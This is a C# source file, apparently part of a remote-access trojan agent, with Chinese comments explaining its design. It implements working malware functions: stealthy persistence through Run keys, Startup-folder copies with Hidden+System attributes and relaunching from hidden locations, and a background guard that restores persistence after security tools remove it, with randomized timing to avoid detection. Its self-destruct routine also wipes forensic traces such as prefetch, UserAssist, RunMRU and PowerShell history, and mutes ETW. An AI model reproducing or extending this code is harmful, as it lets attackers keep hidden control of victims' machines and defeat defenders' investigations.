// 自动拆分自 YjAgent.cs（1.0.7）
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public partial class Executor
    {
        static bool Contains(List<string> list, string s)
        {
            for (int i = 0; i < list.Count; i++)
                if (string.Equals(list[i], s, StringComparison.OrdinalIgnoreCase)) return true;
            return false;
        }

        /// <summary>把一个文件彻底删掉：清属性 → File.Delete → 失败则交给延迟 cmd。</summary>
        // 不能只靠 `cmd /c del /f /q`：
        //   ① 驻留副本带 Hidden+System，attrib 未清时 del 在部分环境下静默失败；
        //   ② 进程自身镜像被占用，删除必须延后到进程退出之后。
        // 先在进程内清属性 + File.Delete（Windows 加载器对 exe 镜像带
        // FILE_SHARE_DELETE 打开，删除会成功并标记为「退出时消失」），
        // 失败再退回「ping 延时 + attrib + del」的独立 cmd。
        static bool Nuke(string path)
        {
            if (string.IsNullOrEmpty(path)) return false;
            try
            {
                if (!File.Exists(path)) return true;
                try { File.SetAttributes(path, FileAttributes.Normal); }
                catch (Exception) { }
                try
                {
                    File.Delete(path);
                    if (!File.Exists(path)) return true;
                }
                catch (Exception) { }
                // 兜底：独立 cmd，先清属性再删，ping 制造 2 秒延迟等本进程释放句柄
                Process.Start(new ProcessStartInfo("cmd.exe",
                    "/c ping -n 3 127.0.0.1 >nul & attrib -h -s -r -a \"" + path +
                    "\" & del /f /q \"" + path + "\"")
                { CreateNoWindow = true, UseShellExecute = false, WindowStyle = ProcessWindowStyle.Hidden });
                return true;
            }
            catch (Exception) { return false; }
        }

        void CmdSelfDestruct(Dictionary<string, object> args, EmitFn emit)
        {
            // 反取证不再是操作员命令，而是自毁的固定第一步：
            // 先把自己这台机器上留下的执行痕迹抹干净，再拆驻留、删文件。
            // 顺序不能反，反过来（先删文件再清痕迹）会留下「某文件被删」
            // 这条更显眼的证据，而且此时自身路径可能已经读不到了。
            var notes = new List<string>();

            // 第一步就把进程外看门狗按住，在删文件之前置位，越早越好。
            //
            // 否则整段自毁是白做的：本函数最后 Environment.Exit(0)，看门狗
            // 15 秒后判定「主进程没了」，用同一份文件再拉起一个，或者反复重试
            // 5 次。操作员看到的是「自毁完成」之后机器又上线了。
            Program.DisarmWatchdog();
            if (Owner != null) Owner.TerminateAllTerms();

            // 自身路径必须第一个取：后面任何一个动作都可能让它读不到
            // （ADump 的镜像头处理、PEB 伪装的 ImagePathName 改写）。
            string self = Self();
            if (self.Length == 0) self = Util.SelfPath();

            try { notes.Add("forensic: " + EvasionForensics.Y4("all").Replace("\r\n", " | ")); }
            catch (Exception) { }
            try { EvasionCred.EtwAll(); notes.Add("etw: muted"); }
            catch (Exception) { }
            try
            {
                var fa = new Dictionary<string, object>();
                fa["target"] = "all";
                EvasionDeep.Xb("", fa, Quiet);
                notes.Add("clean: prefetch / userassist / runmru / recent / pshistory");
            }
            catch (Exception) { }

            // ---- 拆驻留：先把「指向我们」的注册表值全部找出来并删掉，
            //      同时把它们的值内容记下来，那些文件也要一起删。
            //      否则注册项删了、文件还躺在 %APPDATA% 里，取证一眼就看见。
            var victims = new List<string>();
            if (self.Length > 0) victims.Add(self);

            // 台账里的副本：启动目录副本、缓存目录伪装副本、AutoOps 叠加的
            // 副本都不写注册表，只靠上面那段反查永远删不到。
            try
            {
                List<string> landed = Landed();
                for (int i = 0; i < landed.Count; i++)
                    if (!Contains(victims, landed[i])) victims.Add(landed[i]);
                if (landed.Count > 0) notes.Add("台账: " + landed.Count + " 个副本");
            }
            catch (Exception) { }

            try
            {
                List<string> names = FindOwnRunValues(self);
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                {
                    if (k != null)
                    {
                        for (int i = 0; i < names.Count; i++)
                        {
                            try
                            {
                                string v = k.GetValue(names[i]) as string;
                                string t = CleanRunPath(v);
                                // 只删「落在驻留目录里」的文件，绝不碰用户自己的启动项
                                string dir = "";
                                try { dir = Path.GetDirectoryName(t); }
                                catch (Exception) { }
                                if (t.Length > 0 && dir.Length > 0 && IsResideDir(dir)
                                    && !Contains(victims, t))
                                    victims.Add(t);
                                k.DeleteValue(names[i], false);
                                notes.Add("registry:" + names[i]);
                            }
                            catch (Exception) { }
                        }
                    }
                }
            }
            catch (Exception) { }
            try
            {
                Util.RunCapture("schtasks.exe", "/delete /tn \"" + RunName + "\" /f", 10000);
                notes.Add("schtask");
            }
            catch (Exception) { }
            // AutoOps 叠加的两种驻留也要一并拆掉，否则「自毁」只删了一半。
            try
            {
                var a = new Dictionary<string, object>();
                a["action"] = "del";
                a["name"] = RunName;
                EvasionDeep.Xd("", a, Quiet);
                notes.Add("wmi subscription");
            }
            catch (Exception) { }
            try
            {
                var a = new Dictionary<string, object>();
                a["action"] = "del";
                a["guid"] = "{" + Util.MutexName() + "}";
                EvasionDeep.Xe("", a, Quiet);
                notes.Add("active setup");
            }
            catch (Exception) { }
            // IFEO（sticky keys）与 Startup 目录快捷方式也可能被叠加过
            try
            {
                var a = new Dictionary<string, object>();
                a["action"] = "del";
                EvasionDeep.Xc("", a, Quiet);
                notes.Add("ifeo");
            }
            catch (Exception) { }

            // ---- 删文件：自身 + 台账副本 + 注册表指向的驻留副本 ----
            // 先按内容扫一遍驻留目录，把「旧版本载荷留下的、台账里没有的」也捞进来。
            // 放在删之前，因为删完之后自身文件就没了，没法再比对内容。
            try { ScanResideCopies(self, victims); } catch (Exception) { }

            int killed = 0;
            for (int i = 0; i < victims.Count; i++)
            {
                try { if (Nuke(victims[i])) killed++; } catch (Exception) { }
            }
            notes.Add("files: " + killed + "/" + victims.Count + " 已删除");

            try
            {
                // 编译期 debug 日志与加壳 stub 的调试文件，都是「我来过」的直接证据
                string tmp = Path.GetTempPath();
                string[] junk = { "yj_cs.log", "yj_pack_dbg.txt" };
                for (int i = 0; i < junk.Length; i++)
                {
                    try
                    {
                        string f = Path.Combine(tmp, junk[i]);
                        if (File.Exists(f)) { File.SetAttributes(f, FileAttributes.Normal); File.Delete(f); }
                    }
                    catch (Exception) { }
                }
                string[] ps1 = Directory.GetFiles(tmp, "yj_*.ps1");
                for (int i = 0; i < ps1.Length; i++)
                {
                    try { File.SetAttributes(ps1[i], FileAttributes.Normal); File.Delete(ps1[i]); }
                    catch (Exception) { }
                }
                notes.Add("temp: 日志与临时脚本已清");
            }
            catch (Exception) { }

            emit(Utf8("自毁完成:\n  " + string.Join("\n  ", notes.ToArray())), true, 0);
            Thread.Sleep(600);
            Environment.Exit(0);
        }

        // 「运行后自动行动」的唯一入口。
        //
        //   ① AutoHide 与 AutoPersist 是两件独立的事，不能写成 else if：
        //      勾了自动隐藏就永远不自启，重启即失联；勾了自动自启就永远不隐藏，
        //      桌面上那个 exe 一直在。
        //   ② hide 只复制不接管。复制完必须把隐藏副本拉起来、自己退出，
        //      否则跑的还是原来那个可见文件。
        //   ③ 拉起副本必须晚于本进程释放单实例 Mutex，否则新进程
        //      created=false 直接 return，迁移等于自杀。
        //      顺序：ReleaseMutex/Dispose → Process.Start → Exit。
        public void AutoReside()
        {
            if (!Cfg.AutoHide && !Cfg.AutoPersist) return;
            try
            {
                string self = Self();
                if (string.IsNullOrEmpty(self)) self = Util.SelfPath();
                if (string.IsNullOrEmpty(self)) return;

                // 已身处任意一个驻留目录 = 迁移早已完成，只需补持久化，不再二次迁移。
                //
                // 必须用 IsResideDir 遍历全部候选目录，不能硬编码单一目录：
                // HideSelf 每次从 9 个候选里随机挑，只认其中一个时，副本落在
                // 别的目录会被判为「尚未隐藏」，于是再迁移、再拉起，实测连锁
                // 迁移 6 代以上。
                // 不用落标记文件：标记本身是取证线索，被清理后会导致无限重迁移。
                bool alreadyHidden = IsResideDir(Path.GetDirectoryName(self));

                string target = self;
                if (Cfg.AutoHide && !alreadyHidden)
                {
                    string np;
                    if (HideSelf("", out np) && np.Length > 0)
                    {
                        target = np;
                        Agent.Log("autohide: " + np);
                    }
                    else Agent.Log("autohide: failed");
                }

                // 隐藏副本必须有一条启动路径，否则重启即失联。
                // 这里先无条件写 Run 项（免管理员、最稳），
                // 再按操作员选的 PersistMethod 叠加更强的驻留。
                if (target != self)
                {
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                        {
                            if (k != null) k.SetValue(RunName, "\"" + target + "\"");
                        }
                        Agent.Log("autohide: HKCU\\Run -> " + target);
                    }
                    catch (Exception) { }
                }

                // 清理指向已不存在文件的旧启动项。
                // 历史版本的 RunName 每次进程启动随机，迁移几代后 HKCU\Run 里
                // 会挂好几条指向同一文件的项；那些文件被替换后这些项就是纯垃圾，
                // 既是取证线索，也让 unpersist 之后仍有残项残留。
                try
                {
                    List<string> stale = FindOwnRunValues(target);
                    using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                    {
                        if (k != null)
                        {
                            for (int i = 0; i < stale.Count; i++)
                            {
                                string v = k.GetValue(stale[i]) as string;
                                if (string.IsNullOrEmpty(v)) continue;
                                string t = v.Trim().Trim('"');
                                if (t.Length == 0) continue;
                                // 保留当前有效目标，其余一律清掉
                                if (string.Equals(t, target, StringComparison.OrdinalIgnoreCase)) continue;
                                if (File.Exists(t)) continue;
                                try { k.DeleteValue(stale[i], false); Agent.Log("run: pruned " + stale[i]); }
                                catch (Exception) { }
                            }
                        }
                    }
                }
                catch (Exception) { }

                if (Cfg.AutoPersist)
                {
                    var a = new Dictionary<string, object>();
                    a["method"] = Cfg.PersistMethod;
                    a["path"] = target;   // 指向隐藏副本，而不是即将被删的原始文件
                    Run("persist", a, delegate (byte[] d, bool e, int s) { });
                    Agent.Log("autopersist: " + Cfg.PersistMethod + " -> " + target);
                }

                if (target != self)
                {
                    // 拉起隐藏副本。
                    //
                    // 不能用 `cmd /c start "" "路径"`：start 走 ShellExecute，
                    // 按扩展名查 HKCR 关联，行为不可控（驻留名曾是 .tmp/.dat 时
                    // 返回成功但根本不执行）。必须 UseShellExecute=false 直接
                    // CreateProcess，扩展名不参与决策。
                    //
                    // 竞态：子进程启动时会抢单实例 Mutex，而 Mutex 还握在本进程
                    // 手里 → created=false → 子进程立刻退出。所以先放 Mutex，
                    // 再拉起，最后自己退出。
                    // 只 ReleaseMutex 不够：它只放弃所有权，命名对象要等最后一个
                    // 句柄关闭才消失。Dispose 之后仍可能被 .NET 内部引用拖住，
                    // 所以用 OpenExisting 再探测一次。
                    bool ok = false;
                    try
                    {
                        if (Program.Instance != null)
                        {
                            try { Program.Instance.ReleaseMutex(); } catch (Exception) { }
                            try { Program.Instance.Dispose(); } catch (Exception) { }
                            Program.Instance = null;
                        }
                        // 等命名对象真正销毁（最多 2 秒）。Mutex 名字由
                        // build_id 派生，与本进程同名，这里探测的就是它。
                        for (int i = 0; i < 20; i++)
                        {
                            Mutex probe = null;
                            bool stillThere = true;
                            try
                            {
                                probe = Mutex.OpenExisting(Util.MutexName());
                            }
                            catch (WaitHandleCannotBeOpenedException) { stillThere = false; }
                            catch (Exception) { stillThere = false; }
                            finally
                            {
                                if (probe != null) { try { probe.Dispose(); } catch (Exception) { } }
                            }
                            if (!stillThere) break;
                            Thread.Sleep(100);
                        }
                        var psi = new ProcessStartInfo(target);
                        psi.UseShellExecute = false;
                        psi.CreateNoWindow = true;
                        psi.WorkingDirectory = Path.GetDirectoryName(target);
                        Process.Start(psi);
                        ok = true;
                        Agent.Log("relaunch: " + target);
                    }
                    catch (Exception ex) { Agent.Log("relaunch fail: " + ex.Message); }

                    if (ok) Environment.Exit(0);
                }
            }
            catch (Exception) { }
        }

        // ================================================ 持久化看护 ==
        // 启动项被清掉之后没人补，是「重启后永久失联」的独立成因之一。
        // 360 / 火绒 / 启动项管理器最基础的功能就是列出 HKCU\Run 与启动目录
        // 并一键清理；清理发生在运行时，载荷活着、连接正常，操作员看不到异常，
        // 直到下一次重启才「突然不上线」。
        //
        // 语义与 Python 侧 ops.repair_missing + _start_guard 对齐：
        //   * 只补自己写过的那几条，不把所有手法再装一遍，避免堆特征
        //   * 只读判断，发现缺失才写
        //   * 全程静默，失败不影响主循环
        public void StartResidencyGuard()
        {
            if (!Cfg.AutoPersist && !Cfg.AutoHide) return;
            if (GuardStarted) return;
            GuardStarted = true;

            var t = Evasion.Bg(delegate ()
            {
                // 首轮延迟：让回连、AutoReside、AutoOps 先跑完，
                // 避免和它们抢注册表写入（会互相覆盖对方的项）。
                // 注意：SleepGate / Running 都是 Agent 的实例成员，
                // Executor 里必须经 Owner 访问，直接写会编译不过。
                Agent own = Owner;
                if (own == null) return;
                own.SleepGate.WaitOne(90000 + new Random().Next(0, 30000), false);
                while (own.Running)
                {
                    try { GuardOnce(); }
                    catch (Exception) { }
                    // 周期取 2~3 分钟随机：固定节律本身就是行为特征
                    own.SleepGate.WaitOne(120000 + new Random().Next(0, 60000), false);
                }
            }, null);
            t.IsBackground = true;
            t.Start();
        }

        static bool GuardStarted = false;

        /// <summary>单轮检查：启动项 / 启动目录副本是否还在，缺则补。</summary>
        static void GuardOnce()
        {
            string self = Self();
            if (string.IsNullOrEmpty(self) || !File.Exists(self)) return;
            var notes = new List<string>();

            // ① HKCU\Run：Cfg.PersistMethod 为 auto / run 时它就该在。
            //    判据是「存在任一条指向本进程文件的值」，而不是只认 RunName
            //    RunName 由 build_id 派生，但历史上可能写入过别的名字。
            if (Cfg.AutoPersist)
            {
                bool hasRun = false;
                try
                {
                    using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, false))
                    {
                        if (k != null)
                        {
                            string[] names = k.GetValueNames();
                            for (int i = 0; i < names.Length; i++)
                            {
                                string v = k.GetValue(names[i]) as string;
                                if (string.IsNullOrEmpty(v)) continue;
                                if (v.IndexOf(self, StringComparison.OrdinalIgnoreCase) >= 0)
                                { hasRun = true; break; }
                            }
                        }
                    }
                }
                catch (Exception) { }

                if (!hasRun)
                {
                    try
                    {
                        using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                        {
                            if (k != null)
                            {
                                k.SetValue(RunName, "\"" + self + "\"");
                                notes.Add("run: 已补写 " + RunName);
                            }
                        }
                    }
                    catch (Exception ex) { notes.Add("run 补写失败: " + ex.GetType().Name); }
                }

                // ② 启动目录副本：只检查台账里登记过的那些路径，
                //    不重新挑名字，换名字等于每次补装都堆一份新副本。
                try
                {
                    string sdir = Path.Combine(Environment.GetFolderPath(
                        Environment.SpecialFolder.ApplicationData),
                        @"Microsoft\Windows\Start Menu\Programs\Startup");
                    List<string> landed = Landed();
                    bool anyInStartup = false;
                    for (int i = 0; i < landed.Count; i++)
                    {
                        string p = landed[i];
                        if (string.IsNullOrEmpty(p)) continue;
                        string pd = Path.GetDirectoryName(p);
                        if (pd == null) continue;
                        if (!string.Equals(Path.GetFullPath(pd), Path.GetFullPath(sdir),
                                           StringComparison.OrdinalIgnoreCase)) continue;
                        if (File.Exists(p)) { anyInStartup = true; break; }
                    }
                    if (!anyInStartup && Directory.Exists(sdir))
                    {
                        // 补装前先扫掉旧副本：台账是内存里的，进程重启就空了，
                        // 磁盘上却还留着上一代的副本。不扫的话「重启→补装」
                        // 每轮都会多堆一份。
                        PruneStartupCopies(sdir, self);
                        string dst = Path.Combine(sdir, PickResideName(sdir));
                        File.Copy(self, dst, true);
                        try
                        {
                            File.SetAttributes(dst,
                                FileAttributes.Hidden | FileAttributes.System);
                        }
                        catch (Exception) { }
                        MarkLanded(dst);
                        notes.Add("startup: 已补 " + Path.GetFileName(dst));
                    }
                }
                catch (Exception ex) { notes.Add("startup 补装失败: " + ex.GetType().Name); }
            }

            if (notes.Count > 0) Agent.Log("guard: " + string.Join(" | ", notes.ToArray()));
        }

        // ================================================ 自身路径缓存 ==
        // ADump() 会把镜像头 0x1000 字节清零，之后 Process.MainModule 读不到
        // 路径（PE 头没了，ModuleInfo 构造失败），SelfPath() 返回空串。
        // hide / persist / selfdestruct 全依赖真实路径，拿到空串就是静默失效：
        // 命令回了 OK，实际什么都没做。所以在破坏性动作之前先钉死一次。
        public static string SelfCached = "";

    }
}
